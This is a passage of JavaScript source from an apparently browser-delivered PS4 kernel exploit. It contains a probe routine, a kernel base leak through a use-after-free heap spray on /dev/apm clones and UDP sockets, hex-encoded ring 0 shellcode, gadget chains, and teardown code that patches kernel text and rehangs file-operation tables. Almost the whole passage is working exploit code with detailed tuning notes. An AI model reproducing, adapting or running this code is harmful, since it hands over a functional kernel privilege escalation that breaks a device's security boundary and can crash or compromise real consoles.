   `xor eax,eax ; ret`, and the handles are rehung onto the copies. The cdevs
   leak until reboot, which is harmless.

   In a browser this is not optional and not something to do later: the page
   can go away at any moment, and that moment is the one that hangs. */
let PADDING = 0;   /* set by setFirmware */
const OFF_STUB = 0x100, OFF_DEVS = 0x110, OFF_QUEUES = 0x170;
const RET0 = 0x00c3c031;             /* xor eax,eax ; ret */

/* The rehang used to be two ring 0 reads and sometimes a write per handle,
   each its own gate entry -- some 660 of them for 220 handles, in a row. The
   same arithmetic as the spray: put the loop in ring 0 and it is one entry.
   The two bodies below were checked against a disassembler before they were
   ever sent, because a wrong jump displacement here is a dead console. */
function rehangRing0(k, room, ofs, list, from, copy) {
  if (!list.length || list.length > 256 || !from) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");                                   /* moved = 0 */
  c.hex("48be").qw(plus(room, STAGE));             /* rsi = the fd list */
  c.hex("48b9").qw(splitNum(list.length));         /* rcx = how many */
  c.hex("49b8").qw(ofs);                           /* r8  = open file array */
  c.hex("49b9").qw(from);                          /* r9  = the table to replace */
  c.hex("49ba").qw(copy);                          /* r10 = our copy */
  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;                       /* fo_close */
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  /* Taking the table from the first handle is wrong on a second run: that one
     already points at our copy, and every handle still on the original would
     then look foreign and be skipped. */
  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  /* A neutralised close entry is not the whole story: exit1() also runs
     knote_fdclose() for every descriptor, and that does not go through
     fo_close. Our notes hang on clones freed long ago, so walking them at
     exit reads dead memory. kqueue_close takes the note array length from
     the high half of the quadword at kq+0xa0; with it at zero nothing is
     walked at all. */
  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);                        /* f_data sits at the front */
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

/* ------------------------------------------------------------ the probe */

/* Read a two-int sysctl as a string. Read only, no allocation the exploit
   depends on, and a refusal is reported rather than thrown: on a firmware
   this code has never run on, "EPERM" is an answer too. */
function sysctlString(a, b, size) {
  const mib = alloc(8);
  mib.dv.setUint32(0, a, true);
  mib.dv.setUint32(4, b, true);
  const buf = alloc(size);
  buf.u8.fill(0);
  const len = alloc(8);
  len.dv.setUint32(0, size, true);
  len.dv.setUint32(4, 0, true);
  const rc = sc(S.sysctl, mib.at, 2, buf.at, len.at, 0, 0).i32;
  if (rc !== 0) return "errno " + host().errno();
  const n = Math.min(len.dv.getUint32(0, true) >>> 0, size);
  let s = "";
  for (let i = 0; i < n; i++) {
    const c = buf.u8[i];
    if (!c) break;
    s += String.fromCharCode(c);
  }
  return s.replace(/[^\x20-\x7e]/g, " ").replace(/\s+/g, " ").trim() || "(empty)";
}

/* Fires nothing. It opens device nodes without closing them, which is what
   the exploit does anyway, and it opens and closes sockets. No unit is spent:
   a unit is only spent when its clone is freed, and nothing is freed here. */
export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  if (!setFirmware(ctx.fw, { probeOnly: true })) {
    ctx.mark("AG", "no kernel stage for firmware " + ctx.fw + " -- refusing");
    return { ok: false, reasons: ["unsupported firmware " + ctx.fw] };
  }
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  /* A probe runs before any leak and its findings decide whether the leak is
     even worth a take, so they have to reach the host. attempt() turns the
     log on for a run; the probe never calls attempt(), and without this the
     whole report stayed in the pane on the television. */
  LOG_LIVE = true;
  say("=== PROBE START " + new Date().toISOString() + " ===");
  say("probe firmware " + FW_KEY + " build " + BUILD_TAG + " host=raw13");
  postLogNow();

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  /* What the kernel says about itself. This is the question the 14.02 recon
     turns on: did the kernel get rebuilt, or did only the browser move? Two
     read only sysctls, and a refusal is reported as a result. */
  try {
    out.kernel = sysctlString(1, 2, 256) + " | " + sysctlString(1, 3, 512);
  } catch (kernelError) {
    out.kernel = "unavailable: " + ((kernelError && kernelError.message) || kernelError);
  }

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  /* /dev/apm is a cloning node: each open makes a new numbered unit, and that
     unit exists only while the descriptor is held. So they are not a resource
     the sandbox hands out -- we make them. Held open on purpose here; closing
     one is what frees its clone, and that is the free the exploit needs, not
     something to do while counting. */
  const held = [];
  for (let i = 0; i < 20; i++) {
    const fd = sc(S.open, cstr("/dev/apm").at, 0).i32;
    if (fd < 0) break;
    held.push(fd);
  }
  out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
  if (!held.length) no("/dev/apm cannot be opened in this sandbox");

  const open = [], refused = [];
  for (let u = 0; u < 32; u++) {
    const fd = sc(S.open, cstr("/dev/apm" + u).at, 0).i32;
    if (fd >= 0) { open.push(u); sc(S.close, fd); }
    else if (refused.length < 3) refused.push(u + ":e" + host().errno());
  }
  out.units = open.length;
  out.unitList = open.length ? open.join(",") : "none";
  out.unitRefused = refused.join(" ") || "-";
  if (open.length < 3) no("only " + open.length + " apm units with " + held.length + " clones held");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  /* How wide the window would be. Setting the option allocates in the zone
     the exploit uses, but nothing was freed here, so there is no hole to
     win -- the sockets are closed again right after. */
  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    /* Measure it the way the real run does it: batched and prebuilt.
       Unbatched, the probe reported 16 ms where the run sits under one -- a
       number pointing the wrong way is worse than no number. */
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const prepared = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { prepared.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { prepared.length = 0; break; }
      }
      if (prepared.length) {
        host().runPrepared(prepared[0]);                       /* warm up */
        t0 = performance.now();
        for (let i = 0; i < prepared.length; i++) host().runPrepared(prepared[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + prepared.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  /* one item per line: the console log pane cuts at the right edge, and a
     single long line loses whichever number mattered */
  say("probe libc   " + out.libc);
  say("probe kernel " + out.kernel);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + " units, a run needs 3");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

/* --------------------------------------------------------------- the run */

/* Bumped by hand whenever the leak diagnostics change. The PS4 appcache is
   aggressive and silent, so a stale script is indistinguishable from a real
   result until this tag is printed. */
const BUILD_TAG = "leak37-walk";

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  const leakOnlyMode = !!opts.leakOnly;
  STATE.retry = false;
  LOG_LIVE = true;
  say("=== RUN START " + new Date().toISOString() + " ===");
  say("afterglow -- ps4 kernel exploit, firmware " + FW_KEY + " (raw13 host)");
  /* Cache is the quietest failure mode this project has: the PS4 serves the
     previous afterglow.js from appcache and the console reports yesterday's
     numbers with today's confidence. Every leak run prints the tag it was
     built with, so a stale script is one glance away instead of one hour. */
  say("afterglow -- build LEAK37 walk, script " + (typeof BUILD_TAG === "string" ? BUILD_TAG : "?"));
  /* A marker on the disk before the first kernel operation. If the console
     dies, the last line in leak-dump.txt is the last stage that ran. */
  postLogNow();
  if (ctx.params && ctx.params.get("dry") === "1") {
    say("dry run -- page is live, no kernel operation attempted");
    postLogNow();
    return true;
  }

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  /* the free and the refill have to happen on one core, or they land in
     different per cpu buckets and the hole is never refilled */
  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");

  /* Is the kernel already open? A reload on a console that has been done once
     would otherwise burn triggers against a kernel that is already patched --
     and the enabler restarting SceShellUI is exactly what makes the browser
     reload. rwx mmap is the cheapest question that only answers yes after a
     successful run. */
  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

  const shot = shooter(gad);
  if (leakOnlyMode) shot.ignoreSpent = true;
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  /* ---- the kernel base ------------------------------------------------- */

  /* A base handed in on the URL. The leak is the expensive part in shots, and
     a boot only grants a handful, so a caller that already knows the base --
     from a leak run in this same boot -- makes the dump its first take. Never
     across a reboot: ASLR moves the base, and a read at a stale base faults
     inside the kernel with no way back. */
  if (!STATE.base) {
    const bArg = ((ctx.params && ctx.params.get("base")) || "").trim();
    const bm = /^0x([0-9a-fA-F]{1,16})$/.exec(bArg);
    if (bm) {
      const bs = bm[1].toLowerCase().padStart(16, "0");
      const b = v(parseInt(bs.slice(8), 16), parseInt(bs.slice(0, 8), 16));
      if (((b.low >>> 0) % 0x4000) === 0) {
        STATE.base = b;
        say("[1] base " + text(b) + " handed in on the URL -- leak skipped");
      } else {
        say("[1] base " + text(b) + " is off the 16 KiB grid -- ignored");
      }
    }
  }

  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);
    STATE.winAlloc = win;

    const r = shot.take(function (c) {
      /* round down to the start of the slab, so the window also covers the
         neighbours that sit below the freed object */
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    /* four kernel pointers spaced 0x20/0x40/0x50 apart identify the object */
    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    /* One pointer is enough on its own: the base sits on a 16 KiB grid, so
       the anchor can only ever show up at a single offset within a page. This
       runs even when the signature matched, because two methods that agree
       are worth more than one that cannot be checked -- and a wrong base
       sends the next chain straight through a nonsense descriptor table,
       which is the likeliest way this step takes the console with it. */
    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    STATE.leakFound = found;
    STATE.leakVoted = voted;

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + (leakOnlyMode ? " -- continuing, this run only reads" : " -- stopping here"));
      if (!leakOnlyMode) return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      say("[1] " + text(found) + " is not on the 16 KiB grid"
          + (leakOnlyMode ? " -- reporting it anyway" : " -- not a base, stopping here"));
      if (!leakOnlyMode) return false;
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      say("    why: " + (shot.why || "no reason recorded")
          + " | units spent " + Object.keys(STATE.units).length
          + " | fired " + shot.fired + " | queues " + shot.queues.length
          + " | primed " + (shot.primed === undefined ? "-" : shot.primed)
          + " errno " + (shot.primeErr === undefined ? "-" : shot.primeErr));
      if (r === null && shot.sprayed === 0) {
        say("    no free apm unit left -- this boot is spent, reboot the console.");
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    /* Keep it across attempts even in leak mode. The base is per boot, not
       per run, so a second attempt that re-derives it spends shots on a
       question it already answered -- and on a dirty heap it answers wrong. */
    STATE.base = kbase;
    say("    base " + text(kbase));
    postLogNow();
  }

  /* ---- leak only ------------------------------------------------------- *
   * Everything above this line reads. Everything below it writes. A caller
   * that asked for leakOnly gets the base it came for and a header dump that
   * says whether that base is really the start of the kernel image, then the
   * run ends -- no patch, no bootstrap, no enabler. That makes the anchor
   * testable on a firmware that has no verified patch table, which is the
   * only way to find out whether 14.00's anchor still lands on 14.02. */
  if (opts && opts.leakOnly) {
    /* Set by the known-layout dump path so the tail of the run can say what
       landed. Declared out here because that path is one branch deep. */
    let sliceWrote = 0;
    let dumpAttempted = false;
    const grid = ((kbase.low >>> 0) % 0x4000) === 0;
    if (!grid) {
      say("leak-only base    " + text(kbase) + "  (not on the grid -- no header read)");
    }
    /* The anchor is a firmware constant, and 14.02 has no image to read it
       out of. But the window the leak hands back is full of kernel pointers,
       and the true base has to sit below all of them and inside one image
       length of the lowest one. Printing them lets the base be derived from
       the data instead of assumed from 14.00. */
    const win = STATE.winAlloc;
    say("leak-only found   " + (STATE.leakFound ? text(STATE.leakFound) : "none")
        + "  voted " + (STATE.leakVoted ? text(STATE.leakVoted) : "none"));
    if (win) {
      /* A 0xffffffff in a kernel slab is not automatically a pointer: a 32 bit
         field holding a small value beside a -1 forms exactly that qword, and
         the first dump was made of them. The exploit already carries the
         distinction -- text pointers are 0xffffffff_8xxxxxxx and above, heap
         pointers have hi in [0xffff0000,0xffffff00) -- so classify first and
         only run address arithmetic over what can be an address. */
      const textP = [], heapP = [], neg32 = [], userP = [];
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = qAt(win, off);
        const lo = a.low >>> 0, hi = a.hi >>> 0;
        if (lo === 0 && hi === 0) continue;
        /* 0xffffffff_ffffffff is two -1 fields sitting side by side, and
           0xffffffff_fffffffe is -2. Both satisfy "hi is -1 and low looks
           large", and both poison the band: one of them sets maxP to
           0xffffffff, floor becomes maxP - IMG_MAX, and the candidate loop
           runs zero times. A real image pointer never lives in the last
           16 bytes of the 32 bit space. */
        if (hi === 0xffffffff && lo >= 0x80000000 && lo < 0xfffff000)
          textP.push({ off: off, low: lo });
        else if (hi >= 0xffff0000 && hi < 0xffffff00) heapP.push({ off: off, low: lo });
        else if (hi === 0xffffffff) neg32.push({ off: off, low: lo });
        else if (hi < 0xffff0000) userP.push({ off: off, low: lo, hi: hi });
      }
      say("leak-only classes  text=" + textP.length + " heap=" + heapP.length
          + " neg32=" + neg32.length + " user=" + userP.length);

      /* Did the reclaim land? The kernel copies `body` into the freed 128 byte
         zone, and body carries this process's frame pointer at +0x58. Find
         that exact value and the object in the window is ours; fail to find
         it and the window belongs to somebody else, which makes the anchor a
         later question than the free and the refill. */
      const fr = shot && shot.frameAt;
      const pv = shot && shot.pivotAt;
      let objOff = -1, slabBest = null, own = [];
      if (fr) {
        const hits = [];
        for (let off = 0; off + 8 <= TUNE.window; off += 8) {
          const a = qAt(win, off);
          if (a.hi === fr.hi && (a.low >>> 0) === (fr.low >>> 0)) hits.push(off);
        }
        /* A hit only proves a copy of our body if the second field agrees too:
           the pivot gadget sits at +0x38, the frame pointer at +0x58. One
           value matching is a coincidence -- the previous run had exactly one
           at offset 0 -- two of them 0x20 apart inside a 128 byte slot is the
           object. */
        own = hits.filter(function (o) {
          if (o < 0x58 || (o - 0x58) % 0x80 !== 0) return false;
          const base = o - 0x58;
          if (!pv || base + 0x40 > TUNE.window) return false;
          const q = qAt(win, base + 0x38);
          return q.hi === pv.hi && (q.low >>> 0) === (pv.low >>> 0);
        });
        say("leak-only body     " + own.length + " verified of " + hits.length
            + " frame hit(s)");
        if (own.length) {
          objOff = own[0] - 0x58;
          say("leak-only object   +" + hex32(objOff) + " in the slab");
        }
      }

      /* Where the slab is. A page holding pointers into itself shows up as a
         cluster of values inside one 16 KiB page, and that names the address
         the leak copied from without needing a kernel base at all. */
      if (heapP.length) {
        const seen = {}, best = [];
        for (let i = 0; i < heapP.length; i++)
          seen[(heapP[i].low & ~0x3fff) >>> 0] = true;
        for (const b in seen) {
          const base = Number(b);
          let n = 0;
          for (let i = 0; i < heapP.length; i++)
            if (heapP[i].low >= base && heapP[i].low < base + 0x4000) n++;
          best.push({ base: base, n: n });
        }
        best.sort(function (x, y) { return y.n - x.n; });
        for (let i = 0; i < best.length && i < 3; i++)
          say("leak-only slab     " + hex32(best[i].base) + "  n=" + best[i].n);
        slabBest = best.length ? best[0] : null;
      }

      /* The base, from a table instead of a vote. A vote only says "somewhere
         in this band": every candidate collects a point from every pointer, so
         the tally comes back flat and 18 bases tie. A table says "this object
         lives at this offset", and a pointer equal to base+offset exists for
         exactly one base. Six offsets are known from 14.00; two hits settle
         it, and a wrong candidate scores zero. */
      const KNOWN = [
        ["anchor", (K && K.anchor) || 0x00e6c60], ["swap_rbp", 0x0a80f68],
        ["prison0", 0x111fa18], ["rootvnode", 0x2136e90],
        ["padding", 0x0b39d98], ["ghKmem", 0x0466540],
      ];
      /* Inverse Hough: every text pointer P that could BE one of the known
         objects votes for exactly one base, P - rva. The true base collects a
         vote from every known object that is actually referenced; a wrong base
         collects scattered singles. This replaces the image-window band, which
         could never resolve anything -- a translation-invariant window gives
         every candidate in it the same score by construction. */
      const tally = {}, who = {};
      for (let i = 0; i < textP.length; i++) {
        const P = textP[i].low >>> 0;
        for (let k = 0; k < KNOWN.length; k++) {
          const B = (P - KNOWN[k][1]) >>> 0;
          if (B % 0x200000 !== 0) continue;      /* image base is 2 MiB aligned */
          tally[B] = (tally[B] || 0) + 1;
          if (!who[B]) who[B] = [];
          if (who[B].indexOf(KNOWN[k][0]) < 0) who[B].push(KNOWN[k][0]);
        }
      }
      const matches = [];
      for (const b in tally)
        matches.push({ base: Number(b), hit: who[b], n: tally[b] });
      matches.sort(function (x, y) {
        return (y.hit.length - x.hit.length) || (y.n - x.n);
      });
      say("leak-only votes    " + matches.length + " candidates from "
          + textP.length + " pointers");
      for (let i = 0; i < matches.length && i < 3; i++)
        say("leak-only match    " + hex32(matches[i].base) + "  "
            + matches[i].hit.join(",") + " x" + matches[i].n);

        /* The verdict, on one short line. The lines above are the evidence;
           this is the answer, because forty hex dumps are not something to
           read a digit out of. Two independent table hits at one base is not
           a coincidence -- it is the image saying where it starts. */
        const top = matches[0], next = matches[1];
        if (!top || !top.hit.length) {
          say("leak-only VERDICT  NO-BASE");
        } else if (next && top.hit.length === next.hit.length) {
          say("leak-only VERDICT  TIED at " + top.hit.length);
        } else if (top.hit.length === 1) {
          say("leak-only VERDICT  WEAK " + top.hit[0] + " -> " + hex32(top.base));
        } else {
          say("leak-only VERDICT  BASE-OK " + top.hit.join(","));
          say("leak-only BASE     " + text(v(top.base, 0xffffffff)));
          /* the base is now good enough to read through: both objects are
             inside the image by construction, so this cannot fault */
          try {
            const kb = v(top.base, 0xffffffff);
            if (FW_KEY === "14.04") {
              say("leak-only data      prison0/rootvnode skipped (no 14.04 table)");
            } else {
              say("leak-only prison0   " + text(rd8(plus(kb, K.prison0))));
              say("leak-only rootvnode " + text(rd8(plus(kb, K.rootvnode))));
            }
          } catch (e) {
            say("leak-only prison0   read threw: " + String((e && e.message) || e));
          }
        }

        /* Differences inside one image do not depend on the base, so a pair
           that differs by a known amount names both objects even when the
           anchor itself has moved. */
        const want = [];
        for (let a = 0; a < KNOWN.length; a++)
          for (let b = a + 1; b < KNOWN.length; b++)
            want.push({
              d: (KNOWN[b][1] - KNOWN[a][1]) >>> 0,
              n: KNOWN[a][0] + "-" + KNOWN[b][0],
            });
        const pairs = [];
        for (let i = 0; i < textP.length; i++)
          for (let j = i + 1; j < textP.length; j++) {
            const d = (textP[i].low - textP[j].low) >>> 0;
            for (let k = 0; k < want.length; k++)
              if (want[k].d === d)
                pairs.push(want[k].n + " " + hex32(textP[j].low) + "/" + hex32(textP[i].low));
          }
        say("leak-only delta    " + (pairs.length ? pairs.slice(0, 6).join("  ") : "no known pair"));

      /* The whole pointer set, compact. Six per line, no offsets -- the values
         are the data, and they are what a base has to be derived from. */
      const packList = function (tag, arr) {
        for (let i = 0; i < arr.length; i += 6) {
          const row = [];
          for (let j = i; j < arr.length && j < i + 6; j++)
            row.push(hex32(arr[j].low));
          say("leak-only " + tag + " " + row.join(" "));
        }
      };
      packList("txt", textP);
      packList("hpx", heapP);

      /* The object we control, at a kernel address we can now name. Its own
         bytes are the proof of what it is: 0x38 holds the pivot gadget, 0x58
         the frame pointer, the rest zero. Anything beside it that does not
         look like that belongs to somebody else. */
      if (slabBest && objOff >= 0) {
        say("leak-only at       " + hex32((slabBest.base + objOff) >>> 0)
            + " (page +" + hex32(objOff) + ")");
        for (let row = 0; row < 2; row++) {
          const parts = [];
          for (let c = 0; c < 8; c++) {
            const o = objOff + row * 0x20 + c * 4;
            parts.push(o + 4 <= TUNE.window
              ? ("0000000" + (win.dv.getUint32(o, true) >>> 0).toString(16)).slice(-8)
              : "--------");
          }
          say("leak-only dump     +" + hex32(objOff + row * 0x20) + "  " + parts.join(" "));
